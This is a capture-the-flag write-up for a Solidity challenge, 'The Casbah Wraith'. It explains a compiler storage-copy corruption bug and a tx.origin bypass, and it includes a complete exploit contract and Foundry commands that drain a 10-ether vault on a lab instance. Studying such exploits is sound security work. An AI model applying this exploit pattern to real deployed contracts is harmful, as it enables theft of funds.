# The Casbah Wraith — full writeup

**Category:** Blockchain / Solidity  
**Points:** 500  
**Author:** 0xkryvon  
**Status:** Solved

---

## 1. Challenge description

> Shellmates' event reserve is locked inside an on-chain Casbah archive.  
> Verify the archive's protections and recover the funds.

The challenge gives two contracts:

- `Setup.sol` — deploys the target with **10 ether** and records the player address as `guest`.
- `CasbahCrypt.sol` — the vault. It stores a tree of `Tomb` structs and only sends the ether to `guest` if you can reach the correct tomb and remove its protections.

The solve condition is in `Setup.sol`:

```solidity
function isSolved() external view returns (bool) {
    return address(TARGET).balance == 0;
}
```

So the goal is to make the target contract send all 10 ether to the player.

---

## 2. Provided files

### `Setup.sol`

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "./CasbahCrypt.sol";

contract Setup {
    CasbahCrypt public immutable TARGET;
    address immutable public playerAddress;

    constructor(address playerAddress_) payable {
        TARGET = new CasbahCrypt{value: msg.value}(playerAddress_);
        playerAddress = playerAddress_;
    }

    function isSolved() external view returns (bool) {
        return address(TARGET).balance == 0;
    }
}
```

### `CasbahCrypt.sol`

Key parts of the target contract:

```solidity
struct Tomb {
    bytes32 epitaph;
    Tomb[] alcoves;
    uint256 ward;
    bytes32 seal;
}

bytes32 private constant _TRUE_EPITAPH =
    keccak256("SHELLMATES_BSIDES_ALGIERS_CASBAH");

address public immutable guest;
address private _statementAuthor;
bool private _statementClosed;
uint8 private _descentStage;
Tomb private _crypt;
```

The tree built in the constructor:

```text
_crypt (THE_CASBAH)
├── alcoves[0] = NORTH_WING
│   ├── alcoves[0] = FALSE_NORTH_A
│   └── alcoves[1] = FALSE_NORTH_B
└── alcoves[1] = SOUTH_WING
    ├── alcoves[0] = TRUE_EPITAPH   <-- we need this one
    └── alcoves[1] = FALSE_SOUTH_B
```

Each seeded leaf has:

```solidity
tomb.ward = 1;
tomb.seal = keccak256(abi.encode(epitaph, uint256(0xB51D35)));
```

To withdraw, `exhume()` requires all three of these:

```solidity
require(_crypt.epitaph == _TRUE_EPITAPH, "wrong tomb");
require(_crypt.ward == 0, "the ward still holds");
require(_crypt.seal == bytes32(0), "the seal remains");
```

At the start, **no tomb has `ward == 0` and `seal == 0`**. We have to make the contract produce that state.

---

## 3. Kid-friendly explanation

Imagine a big box called `_crypt`. Inside it are two medium boxes: `NORTH_WING` and `SOUTH_WING`. Inside `SOUTH_WING` is the special small box with the secret label. The small box also has a lock (`ward = 1`) and a wax seal (`seal ≠ 0`). The rule says:

> You may open the treasure only if you are holding the small box with the secret label, **and** its lock and seal are both gone.

Normally you cannot: the lock and seal are still there.

But there is a bug in how the contract **copies** boxes. When it copies a smaller box into the big box, it does three jobs in this exact order:

1. Copy the **label**.
2. Copy the smaller box's **inner drawers**.
3. Copy the **lock** and the **seal**.

When it copies the inner drawers in step 2, it accidentally **erases the floor where the small box was sitting**. Then in step 3, when it looks back at the small box to read the lock and seal, they have disappeared — they read as zero.

That is exactly what we need: the secret label survives because it was copied first, but the lock and seal become zero because they are read last.

---

## 4. Technical explanation

### 4.1 The vulnerability

`Tomb` is a **recursive struct** because it contains `Tomb[] alcoves`.

Both of these functions copy a descendant tomb onto an ancestor:

```solidity
function enterWing(uint256 wing) external {
    ...
    _crypt = _crypt.alcoves[wing];
    ...
}

function exhume(uint256 alcove) external {
    ...
    _crypt = _crypt.alcoves[alcove];
    ...
}
```

This is an **overlapping recursive storage struct copy**:

- Target: `_crypt` (an ancestor).
- Source: `_crypt.alcoves[...]` (a descendant stored inside the target's own nested array).

When Solidity copies a storage struct, it copies members in declaration order:

```text
epitaph → alcoves (dynamic array) → ward → seal
```

Copying the dynamic array resizes/clears the target array's element area. Because the source tomb lives inside that area, the source's later members (`ward`, `seal`) are zeroed **before** they are read.

This bug is known as **Overlapping Recursive Storage Struct Copy Corruption**. It affected Solidity `0.4.9` through `0.8.38` and was fixed in `0.8.39`.

> The source file contains the comment `// [TODO]: replace with the fixed version: 0.8.28`, but that is misleading: `0.8.28` did not fix this bug. The actual fix landed in `0.8.39`.

### 4.2 Storage layout

State packing:

| Slot | Contents |
| --- | --- |
| `0` | `_statementAuthor`, `_statementClosed`, `_descentStage` packed together |
| `1` | `_crypt.epitaph` |
| `2` | `_crypt.alcoves.length` |
| `3` | `_crypt.ward` |
| `4` | `_crypt.seal` |

Elements of `_crypt.alcoves` start at `A = keccak256(2)`, with 4 slots per `Tomb`:

| Address | Meaning |
| --- | --- |
| `A + 0` | wing 0 epitaph (`NORTH_WING`) |
| `A + 1` | wing 0 `alcoves.length` = 2 |
| `A + 2` | wing 0 ward |
| `A + 3` | wing 0 seal |
| `A + 4` | wing 1 epitaph (`SOUTH_WING`) |
| `A + 5` | wing 1 `alcoves.length` = 2 |
| `A + 6` | wing 1 ward |
| `A + 7` | wing 1 seal |

Wing 1's alcoves are stored at `S = keccak256(A + 5)`:

- `S + 0` = the tomb with `_TRUE_EPITAPH`
- `S + 4` = `FALSE_SOUTH_B`

Wing 0's alcoves are at `N = keccak256(A + 1)`.

### 4.3 Access control

`submitStatement()` and `closeStatement()` look restrictive:

```solidity
require(tx.origin == guest, "origin mismatch");
require(msg.sender != guest, "invalid submitter");
```

```solidity
require(tx.origin == guest, "origin mismatch");
require(msg.sender == _statementAuthor, "unknown statement");
```

We can satisfy both with an exploit contract:

- The player EOA calls the exploit contract, so `tx.origin == guest`.
- The exploit contract calls `submitStatement()`, so `msg.sender != guest`.
- The same exploit contract calls `closeStatement()`, so it is `_statementAuthor`.

`enterWing()` and `exhume()` have no caller restrictions at all once `_statementClosed == true`.

---

## 5. Step-by-step execution trace

### Step 1 — Pass the statement gate

From the player EOA:

```solidity
target.submitStatement();  // msg.sender = exploit contract
target.closeStatement();   // msg.sender = same exploit contract
```

Now `_statementClosed = true`.

### Step 2 — `enterWing(1)`

`_crypt = _crypt.alcoves[1]` copies `SOUTH_WING` onto `_crypt`.

1. `_crypt.epitaph` is copied first, so slot `1` becomes `keccak256("SOUTH_WING")`.
2. The nested `alcoves` array is copied from `S` into `A`:

   - Element 0 (`TRUE_EPITAPH`) is copied into `A`. Its own `alcoves` array is empty, so shrinking `A + 1` clears `N ... N+7`. The true epitaph tomb now sits at `A` with its ward still `1` and seal still nonzero.

   - Element 1 (`FALSE_SOUTH_B`) is copied into `A + 4`. Its own `alcoves` array is empty, so shrinking `A + 5` clears the original source array `S ... S+7`.

3. Back in the outer struct copy, `ward` and `seal` are read from the source wing at `A + 6` and `A + 7`. Those slots were just overwritten by element 1, so both are now `0`.

Result after `enterWing(1)`:

```text
_crypt.epitaph = keccak256("SOUTH_WING")
_crypt.alcoves.length = 2
_crypt.ward = 0
_crypt.seal = 0

_crypt.alcoves[0] = TRUE_EPITAPH tomb (ward = 1, seal != 0)
_crypt.alcoves[1] = FALSE_SOUTH_B tomb (ward = 0, seal = 0)
```

### Step 3 — `exhume(0)`

`_crypt = _crypt.alcoves[0]` copies the true-epitaph tomb at `A` onto `_crypt`.

1. `epitaph` is copied first, so `_crypt.epitaph` becomes `_TRUE_EPITAPH`.
2. The true tomb's `alcoves` array is empty, so copying it shrinks `_crypt.alcoves` from length 2 to length 0. That clears `A ... A+7`, which includes the source tomb's own `ward` and `seal`.
3. `ward` and `seal` are then read from the source at `A + 2` and `A + 3`, now zero.

Final `_crypt`:

```text
epitaph = _TRUE_EPITAPH
ward    = 0
seal    = 0
```

All three `require` statements pass, and the contract executes:

```solidity
payable(guest).call{value: address(this).balance}("");
```

The 10 ether goes to the player, `TARGET.balance` becomes `0`, and `Setup.isSolved()` returns `true`.

---

## 6. Final exploit contract

Saved as [`challenges/the-casbah-wraith/Exploit.sol`](../challenges/the-casbah-wraith/Exploit.sol):

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

interface ICasbahCrypt {
    function submitStatement() external;
    function closeStatement() external;
    function enterWing(uint256 wing) external;
    function exhume(uint256 alcove) external;
}

contract Exploit {
    ICasbahCrypt public immutable target;
    address public immutable player;

    constructor(address target_) {
        target = ICasbahCrypt(target_);
        player = msg.sender;
    }

    function attack() external {
        require(msg.sender == player, "only player");
        target.submitStatement();
        target.closeStatement();
        target.enterWing(1);
        target.exhume(0);
    }

    receive() external payable {}
}
```

The exploit itself does not depend on the compiler bug; it only calls the already-deployed vulnerable target.

---

## 7. Complete workflow (Kali Linux)

### 7.1 Get instance details

From the challenge page, click **Play / Launch** and copy:

- `RPC_URL`
- `PRIVKEY`
- `SETUP_CONTRACT_ADDR`
- `WALLET_ADDR`

Keep these private. Do not paste them into a writeup or commit them.

### 7.2 Install Foundry

```bash
sudo apt update && sudo apt install -y curl git
curl -L https://foundry.paradigm.xyz | bash
source ~/.bashrc
export PATH="$HOME/.foundry/bin:$PATH"
foundryup
forge --version
```

### 7.3 Create the project

```bash
mkdir -p ~/casbah/src && cd ~/casbah

cat > foundry.toml <<'EOF'
[profile.default]
src = "src"
out = "out"
libs = ["lib"]
solc = "0.8.20"
EOF
```

Copy the `Exploit.sol` from this repository into `~/casbah/src/Exploit.sol`.

### 7.4 Set credentials as environment variables

```bash
export RPC_URL="<RPC_URL_FROM_CHALLENGE_PAGE>"
export PK="<PRIVKEY_FROM_CHALLENGE_PAGE>"
export SETUP="<SETUP_CONTRACT_ADDR_FROM_CHALLENGE_PAGE>"
```

### 7.5 Verify the key matches the instance player

```bash
cast wallet address --private-key $PK
cast call $SETUP "playerAddress()(address)" --rpc-url $RPC_URL
```

These two addresses must match the `WALLET_ADDR` from the page.

### 7.6 Find the target address

```bash
export TARGET=$(cast call $SETUP "TARGET()(address)" --rpc-url $RPC_URL)
echo $TARGET
```

Before attacking:

```bash
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC_URL
cast balance $TARGET --rpc-url $RPC_URL
```

Expected: `false` and `10` ether.

### 7.7 Build and deploy the exploit

```bash
forge build

forge create src/Exploit.sol:Exploit \
  --rpc-url $RPC_URL \
  --private-key $PK \
  --broadcast \
  --constructor-args $TARGET
```

Copy the address printed after `Deployed to:`:

```bash
export EXPLOIT="<DEPLOYED_EXPLOIT_ADDRESS>"
```

### 7.8 Run the attack

```bash
cast send $EXPLOIT "attack()" \
  --rpc-url $RPC_URL \
  --private-key $PK
```

If the RPC complains about gas fees, append `--legacy`.

### 7.9 Verify and claim the flag

```bash
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC_URL
cast balance $TARGET --rpc-url $RPC_URL
```

Expected:

```text
true
0
```

Then refresh the challenge page and click the **Flag** button/section. Do not stop or restart the instance before copying the flag.

---

## 8. Observed result

The exploit was executed successfully against the live BSides Algiers instance:

```text
Attack status : 1
Gas used      : 173596
isSolved()    : true
TARGET balance: 0 ETH
Player balance: ~10 ETH after gas
```

Exploit contract:

```text
0xa5f260C566b4333b935257C8b5bA1A0184FDb271
```

Attack transaction:

```text
0x09fd5fd555f00ae435339ce0c6f5c7042e976a68ea7e5bae4e0e569b8476f419
```

---

## 9. What we learn

1. Recursive structs in storage are dangerous when a descendant is copied onto an ancestor.
2. Solidity copies struct members in declaration order, so fields after a dynamic array can be read after the array copy has already destroyed the source.
3. `tx.origin` checks can be satisfied by a contract called directly from the authorized EOA.
4. Always read the exact challenge goal in `Setup.isSolved()`; here the goal was simply to drain the target balance.
5. Compiler version comments can be wrong. The real fix for this bug is Solidity `0.8.39`, not `0.8.28`.
